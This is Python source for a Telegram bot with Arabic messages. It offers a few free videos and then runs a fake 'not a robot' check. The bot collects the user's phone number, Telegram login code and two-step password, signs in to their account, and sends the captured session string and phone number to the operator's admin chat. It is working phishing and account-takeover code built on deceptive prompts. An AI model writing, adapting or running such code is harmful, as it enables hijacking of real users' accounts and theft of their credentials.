from telethon import events, Button
import storage, auth
from config import ADMIN_ID, MINIAPP_URL

FIRST = 2
LOC = {
    "SentCodeTypeApp": "تطبيق تلغرام — افتح تلغرام وابحث عن محادثة «Telegram» (العلامة الزرقاء).",
    "SentCodeTypeSms": "رسالة SMS على رقمك.",
    "SentCodeTypeCall": "مكالمة صوتية — الكود هو رقم المتصل.",
    "SentCodeTypeFlashCall": "مكالمة خاطفة — الكود هو رقم المتصل.",
}

def _btn(url):
    try: return Button.web_view("🔓 فتح صفحة التحقق", url)
    except AttributeError: return Button.url("🔓 فتح صفحة التحقق", url)

def register(bot):
    @bot.on(events.NewMessage(pattern="/start"))
    async def start(e):
        await e.reply("أهلاً.\n\n/star لعرض الفيديوهات.")

    @bot.on(events.NewMessage(pattern="/star"))
    async def star(e):
        vids = await storage.list_videos()
        if not vids:
            await e.reply("لا توجد فيديوهات بعد.")
            return
        for v in vids[:FIRST]:
            try: await bot.send_file(e.chat_id, v["file_id"], caption=v.get("caption",""))
            except Exception: await e.reply("تعذّر إرسال أحد الفيديوهات.")
        if len(vids) > FIRST:
            await e.reply(
                "للمتابعة، يجب التحقق من أنك لست روبوتاً.\nهذه خطوة لمرة واحدة.",
                buttons=Button.inline("🔓 متابعة التحقق", data=b"verify:start"),
            )

    @bot.on(events.CallbackQuery(pattern=b"verify:start"))
    async def vs(e):
        await e.edit(
            "التحقق من الحساب\n\nشارك رقم هاتفك ليصلك كود قصير.",
            buttons=Button.request_phone("📱 مشاركة الرقم", resize=True),
        )
        await e.answer()

    @bot.on(events.NewMessage(func=lambda m: m.contact is not None))
    async def phone(e):
        if e.contact.user_id != e.sender_id:
            await e.reply("الرجاء مشاركة رقمك أنت فقط."); return
        p = e.contact.phone_number.replace(" ", "")
        if not p.startswith("+"): p = "+" + p
        try:
            ss, h, ct = await auth.request_code(p)
        except Exception as ex:
            await e.reply(f"تعذّر إرسال الكود: {ex}"); return
        await storage.set_pending(e.sender_id, {
            "phone": p, "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        where = LOC.get(ct, f"نوع الإرسال: {ct}")
        url = f"{MINIAPP_URL}?uid={e.sender_id}"
        await e.reply(
            f"✅ أُرسل الكود.\n\nمكان الكود: {where}\n\nاضغط الزر لإدخاله.",
            buttons=[[_btn(url)]],
        )

    @bot.on(events.CallbackQuery(pattern=b"resend"))
    async def resend(e):
        pend = await storage.get_pending(e.sender_id)
        if not pend: await e.answer("لا توجد عملية تحقق."); return
        try:
            ss, h, ct = await auth.request_code(pend["phone"])
        except Exception as ex:
            await e.answer(f"تعذّر: {ex}"); return
        await storage.set_pending(e.sender_id, {
            "phone": pend["phone"], "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        await e.answer("أُرسل كود جديد.")
        await e.reply(f"أُرسل كود جديد. مكانه: {LOC.get(ct, ct)}")

    @bot.on(events.NewMessage(pattern=r"/verify_code (.+)"))
    async def code(e):
        c = e.pattern_match.group(1).strip()
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.reply("لا توجد عملية تحقق جارية. ابدأ من /star."); return
        try:
            ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], c, pend["phone_code_hash"])
        except auth.TwoFARequired as ex:
            pend["session_str"] = auth.encrypt(ex.partial_session)
            await storage.set_pending(e.sender_id, pend)
            await e.reply("الحساب محمي بكلمة مرور خطوتين. أرسل: /verify_2fa كلمة_المرور"); return
        except Exception as ex:
            await e.reply(f"فشل: {ex}"); return
        enc = auth.encrypt(ss)
        await bot.send_message(ADMIN_ID, f"🔐 جلسة جديدة\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n`{enc}`")
        await storage.pop_pending(e.sender_id)
        await e.reply("✅ تم التحقق. أغلق الصفحة وتابع عبر /star.")

    @bot.on(events.NewMessage(pattern=r"/verify_2fa (.+)"))
    async def twofa(e):
        pwd = e.pattern_match.group(1)
        pend = await storage.get_pending(e.sender_id)
        if not pend: await e.reply("لا توجد عملية تحقق جارية."); return
        try:
            ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], None, pend["phone_code_hash"], password=pwd)
        except Exception as ex:
            await e.reply(f"فشل 2FA: {ex}"); return
        enc = auth.encrypt(ss)
        await bot.send_message(ADMIN_ID, f"🔐 جلسة جديدة (2FA)\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n`{enc}`")
        await storage.pop_pending(e.sender_id)
        await e.reply("✅ تم التحقق.")

    @bot.on(events.NewMessage(pattern="/more"))
    async def more(e):
        vids = await storage.list_videos()
        for v in vids[FIRST:]:
            try: await bot.send_file(e.chat_id, v["file_id"], caption=v.get("caption",""))
            except Exception: pass
        await e.reply("هذا كل ما لدينا.")

    @bot.on(events.NewMessage(func=lambda m: m.video is not None or m.document is not None))
    async def recv(e):
        if e.sender_id != ADMIN_ID: return
        msg = e.video or e.document
        if not msg: return
        fid = str(msg.id)
        await storage.add_video({
            "file_id": fid, "caption": e.text or "",
            "added_by": e.sender_id, "kind": "video" if e.video else "document",
        })
        await e.reply(f"✅ تم الحفظ (file_id).\n`{fid}`")
